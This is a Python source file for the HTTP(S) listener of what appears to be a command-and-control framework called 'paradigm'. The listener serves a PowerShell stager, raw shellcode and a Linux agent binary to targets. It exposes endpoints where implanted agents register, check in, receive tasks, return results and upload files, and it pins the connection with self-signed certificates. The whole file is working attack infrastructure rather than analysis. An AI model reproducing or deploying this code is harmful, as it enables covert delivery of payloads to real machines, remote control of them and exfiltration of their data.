#!/usr/bin/env python3
"""HttpListener — HTTP(S) agent-facing server using Flask + werkzeug."""

import hashlib
import ipaddress
import os
import ssl
import tempfile
from datetime import datetime, timezone, timedelta
from threading import Thread

from pathlib import Path

from flask import Flask, request, jsonify, Response, send_from_directory
from termcolor import colored
import werkzeug.serving

from paradigm.server.listeners.base import BaseListener
from paradigm.server.stagers import get_ps_stager


def _generate_self_signed_cert(callback_host: str) -> tuple[str, str, str]:
    """Generate a self-signed cert+key for TLS pinning.

    Returns (cert_pem, key_pem, thumbprint_hex) where thumbprint is
    the uppercase hex SHA-256 of the DER-encoded certificate (matches
    PowerShell's X509Certificate.GetCertHashString("SHA256")).
    """
    from cryptography import x509
    from cryptography.x509.oid import NameOID
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import rsa

    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)

    subject = issuer = x509.Name([
        x509.NameAttribute(NameOID.COMMON_NAME, callback_host),
    ])

    san_names: list = []
    try:
        san_names.append(x509.IPAddress(ipaddress.ip_address(callback_host)))
    except ValueError:
        san_names.append(x509.DNSName(callback_host))

    now_utc = datetime.now(timezone.utc)
    cert = (
        x509.CertificateBuilder()
        .subject_name(subject)
        .issuer_name(issuer)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(now_utc)
        .not_valid_after(now_utc + timedelta(days=365 * 5))
        .add_extension(x509.SubjectAlternativeName(san_names), critical=False)
        .sign(key, hashes.SHA256())
    )

    cert_pem = cert.public_bytes(serialization.Encoding.PEM).decode()
    key_pem = key.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.TraditionalOpenSSL,
        serialization.NoEncryption(),
    ).decode()

    thumbprint = hashlib.sha256(
        cert.public_bytes(serialization.Encoding.DER)
    ).hexdigest().upper()

    return cert_pem, key_pem, thumbprint


class HttpListener(BaseListener):
    """Agent-facing HTTP(S) server using Flask + werkzeug."""

    def __init__(self,
                 listener_id: str,
                 name: str,
                 bind_host: str,
                 bind_port: int,
                 callback_host: str,
                 callback_port: int,
                 tls: bool,
                 storage_dir: str,
                 agents: dict,
                 jobs: dict,
                 queue,
                 results: dict,
                 socketio=None,
                 db=None,
                 job_lock=None,
                 tls_cert_pem: str | None = None,
                 tls_key_pem: str | None = None,
                 tls_thumbprint: str | None = None):
        super().__init__(
            listener_id=listener_id,
            name=name,
            listener_type="http",
            storage_dir=storage_dir,
            agents=agents,
            jobs=jobs,
            queue=queue,
            results=results,
            socketio=socketio,
            db=db,
            job_lock=job_lock,
        )
        self.bind_host = bind_host
        self.bind_port = bind_port
        self.callback_host = callback_host
        self.callback_port = callback_port
        self.tls = tls
        self.tls_cert_pem = tls_cert_pem
        self.tls_key_pem = tls_key_pem
        self.tls_thumbprint = tls_thumbprint

        self.app = Flask(f"listener-{self.id[:8]}")
        self.app.config["MAX_CONTENT_LENGTH"] = 100 * 1024 * 1024  # 100 MB
        self._http_server = None
        self._thread = None

        self._register_routes()

    def _register_routes(self):
        app = self.app

        @app.route("/agent.ps1", methods=["GET"])
        def serve_agent():
            ps_script = get_ps_stager(
                agent_ip=self.callback_host,
                agent_port=self.callback_port,
                use_tls=self.tls,
                tls_thumbprint=self.tls_thumbprint,
            )
            return Response(ps_script, mimetype="text/plain")

        @app.route("/stage", methods=["GET"])
        def serve_stage():
            """Serve the donut-wrapped C agent as raw shellcode for the ASM stager."""
            try:
                from paradigm.server.stagers.shellcode import get_shellcode
                raw = get_shellcode(
                    agent_ip=self.callback_host,
                    agent_port=self.callback_port,
                    use_tls=self.tls,
                    tls_thumbprint=self.tls_thumbprint,
                )
                return Response(raw, mimetype="application/octet-stream")
            except Exception as e:
                return Response(str(e), status=500, mimetype="text/plain")

        @app.route("/stage_linux", methods=["GET"])
        def serve_stage_linux():
            """Serve the Linux ELF agent binary for the Linux ASM stager."""
            try:
                from paradigm.server.stagers.shellcode_linux import get_linux_shellcode
                raw = get_linux_shellcode(
                    agent_ip=self.callback_host,
                    agent_port=self.callback_port,
                )
                return Response(raw, mimetype="application/octet-stream")
            except Exception as e:
                return Response(str(e), status=500, mimetype="text/plain")

        _scripts_dir = Path(__file__).resolve().parent.parent / "scripts"

        @app.route("/scripts/<name>", methods=["GET"])
        def serve_script(name):
            if not _scripts_dir.is_dir():
                return jsonify({"error": "no scripts"}), 404
            return send_from_directory(str(_scripts_dir), name, mimetype="text/plain")

        @app.route("/upload", methods=["POST"])
        def upload():
            data = request.get_json(silent=True) or {}
            result = self.handle_upload(data)
            if "error" in result:
                code = result.pop("code", 500)
                return jsonify(result), code
            return jsonify(result)

        @app.route("/register", methods=["POST"])
        def register():
            data = request.get_json(silent=True) or {}
            result = self.handle_register(data, request.remote_addr)
            return jsonify(result)

        @app.route("/checkin", methods=["POST"])
        def checkin():
            data = request.get_json(silent=True) or {}
            result = self.handle_checkin(data)
            if result.get("action") == "re-register":
                return jsonify(result), 200
            return jsonify(result)

        @app.route("/inwards", methods=["GET"])
        def inwards():
            agent_id = request.args.get("id")
            result = self.handle_inwards(agent_id)
            if result is None:
                return ("", 204)
            if result.get("action") == "re-register":
                return jsonify(result), 200
            return jsonify(result)

        @app.route("/outwards", methods=["POST"])
        def outwards():
            import json as _json
            raw = request.get_data(as_text=True)
            try:
                data = _json.loads(raw)
            except Exception as exc:
                # Find where the parse error is
                pos = getattr(exc, 'pos', None)
                ctx = raw[max(0, (pos or 0)-40):(pos or 0)+40] if pos else raw[:200]
                print(colored("[WARN]", "yellow"),
                      f"/outwards JSON parse error: {exc}"
                      f" | len={len(raw)} pos={pos}"
                      f" | context={ctx!r}", flush=True)
                return jsonify({"error": "invalid JSON body"}), 400
            if data is None:
                print(colored("[WARN]", "yellow"),
                      f"/outwards empty body — content_length={request.content_length}", flush=True)
                return jsonify({"error": "empty body"}), 400
            if not isinstance(data, dict):
                return jsonify({"error": "expected JSON object"}), 400
            result = self.handle_outwards(data)
            if isinstance(result, dict) and "error" in result:
                code = result.pop("code", 500)
                return jsonify(result), code
            return jsonify({"status": "ok"})

    def _build_ssl_context(self):
        """Build SSL context from stored cert/key PEM strings."""
        if not self.tls:
            return None
        if not self.tls_cert_pem or not self.tls_key_pem:
            raise RuntimeError("TLS enabled but no certificate available")
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        # Write PEM to temp files, load into context, then delete
        cert_fd, cert_path = tempfile.mkstemp(suffix=".pem")
        key_fd, key_path = tempfile.mkstemp(suffix=".pem")
        try:
            with os.fdopen(cert_fd, "w") as f:
                f.write(self.tls_cert_pem)
            with os.fdopen(key_fd, "w") as f:
                f.write(self.tls_key_pem)
            ctx.load_cert_chain(cert_path, key_path)
        finally:
            os.unlink(cert_path)
            os.unlink(key_path)
        return ctx

    def start(self):
        ssl_ctx = self._build_ssl_context()
        self._http_server = werkzeug.serving.make_server(
            self.bind_host,
            self.bind_port,
            self.app,
            ssl_context=ssl_ctx,
        )
        # Update bind_port to the actual port assigned by the OS (relevant when 0 is passed)
        actual_port = self._http_server.socket.getsockname()[1]
        if self.bind_port == 0:
            self.bind_port = actual_port
        if self.callback_port == 0:
            self.callback_port = actual_port

        self._startup_error = None
        self._thread = Thread(target=self._serve, daemon=True)
        self._thread.start()
        # give the thread a moment to crash or bind
        self._thread.join(timeout=1.0)
        if self._startup_error:
            raise self._startup_error
        if not self._thread.is_alive():
            raise RuntimeError(f"listener thread died immediately on {self.bind_host}:{self.bind_port}")
        proto = "https" if self.tls else "http"
        print(colored("[LISTENER]", "cyan"),
              f"{self.name} started on {proto}://{self.bind_host}:{self.bind_port}"
              f" (callback {self.callback_host}:{self.callback_port})")

    def _serve(self):
        try:
            self._http_server.serve_forever()
        except Exception as e:
            self._startup_error = e

    def stop(self):
        if self._http_server:
            self._http_server.shutdown()
        if self._thread:
            self._thread.join(timeout=5)
        print(colored("[LISTENER]", "yellow"), f"{self.name} stopped")

    def is_alive(self):
        return self._thread is not None and self._thread.is_alive()

    def to_dict(self):
        proto = "https" if self.tls else "http"
        return {
            "id": self.id,
            "name": self.name,
            "type": self.listener_type,
            "bind_host": self.bind_host,
            "bind_port": self.bind_port,
            "callback_host": self.callback_host,
            "callback_port": self.callback_port,
            "tls": self.tls,
            "tls_thumbprint": self.tls_thumbprint,
            "alive": self.is_alive(),
            "url": f"{proto}://{self.bind_host}:{self.bind_port}",
        }

    def to_persist_dict(self) -> dict:
        d = {
            **super().to_persist_dict(),
            "bind_host": self.bind_host,
            "bind_port": self.bind_port,
            "callback_host": self.callback_host,
            "callback_port": self.callback_port,
            "tls": self.tls,
        }
        if self.tls_cert_pem:
            d["tls_cert_pem"] = self.tls_cert_pem
            d["tls_key_pem"] = self.tls_key_pem
            d["tls_thumbprint"] = self.tls_thumbprint
        return d

    @classmethod
    def from_persist_dict(cls, cfg, *, storage_dir, agents, jobs, queue,
                          results, socketio=None, db=None, job_lock=None):
        tls = cfg["tls"]
        cert_pem = cfg.get("tls_cert_pem")
        key_pem = cfg.get("tls_key_pem")
        thumbprint = cfg.get("tls_thumbprint")
        # Migration: old TLS listeners without a persisted cert get a fresh one
        if tls and not cert_pem:
            cert_pem, key_pem, thumbprint = _generate_self_signed_cert(cfg["callback_host"])
            print(colored("[MIGRATE]", "cyan"),
                  f"Generated persistent cert for listener {cfg.get('name', cfg['id'])}"
                  f" (pin: {thumbprint[:16]}…)")
        return cls(
            listener_id=cfg["id"],
            name=cfg["name"],
            bind_host=cfg["bind_host"],
            bind_port=cfg["bind_port"],
            callback_host=cfg["callback_host"],
            callback_port=cfg["callback_port"],
            tls=tls,
            storage_dir=storage_dir,
            agents=agents,
            jobs=jobs,
            queue=queue,
            results=results,
            socketio=socketio,
            db=db,
            job_lock=job_lock,
            tls_cert_pem=cert_pem,
            tls_key_pem=key_pem,
            tls_thumbprint=thumbprint,
        )

    @classmethod
    def from_request(cls, data, listener_id, *, storage_dir, agents, jobs,
                     queue, results, socketio=None, db=None, job_lock=None):
        bind_port = data.get("bind_port")
        callback_host = data.get("callback_host")
        if bind_port is None or callback_host is None:
            raise ValueError("missing bind_port or callback_host")
        try:
            bind_port = int(bind_port)
            callback_port = int(data.get("callback_port", bind_port))
        except (ValueError, TypeError):
            raise ValueError("bind_port and callback_port must be integers")
        if not (0 <= bind_port <= 65535) or not (0 <= callback_port <= 65535):
            raise ValueError("port must be between 0 and 65535")
        tls = data.get("tls", False)
        cert_pem = key_pem = thumbprint = None
        if tls:
            cert_pem, key_pem, thumbprint = _generate_self_signed_cert(callback_host)
        return cls(
            listener_id=listener_id,
            name=data.get("name", f"listener-{bind_port}"),
            bind_host=data.get("bind_host", "0.0.0.0"),
            bind_port=bind_port,
            callback_host=callback_host,
            callback_port=callback_port,
            tls=tls,
            storage_dir=storage_dir,
            agents=agents,
            jobs=jobs,
            queue=queue,
            results=results,
            socketio=socketio,
            db=db,
            job_lock=job_lock,
            tls_cert_pem=cert_pem,
            tls_key_pem=key_pem,
            tls_thumbprint=thumbprint,
        )


# Backward compatibility alias — all existing imports keep working
Listener = HttpListener
